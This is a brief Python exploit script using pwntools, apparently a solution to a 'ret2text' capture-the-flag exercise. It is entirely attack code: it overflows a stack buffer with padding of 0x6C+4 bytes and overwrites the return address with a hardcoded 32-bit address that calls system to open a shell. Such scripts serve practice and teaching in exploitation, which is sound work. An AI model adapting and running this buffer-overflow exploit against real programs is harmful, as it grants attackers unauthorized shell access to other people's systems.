#!/usr/bin/env python3
from pwn import *

from tool import finish, start

OFFSET = 0x6C + 4
SYSTEM_SH = 0x0804863A

sh = start('ret2text')
sh.sendline(b'A' * OFFSET + p32(SYSTEM_SH))
finish(sh)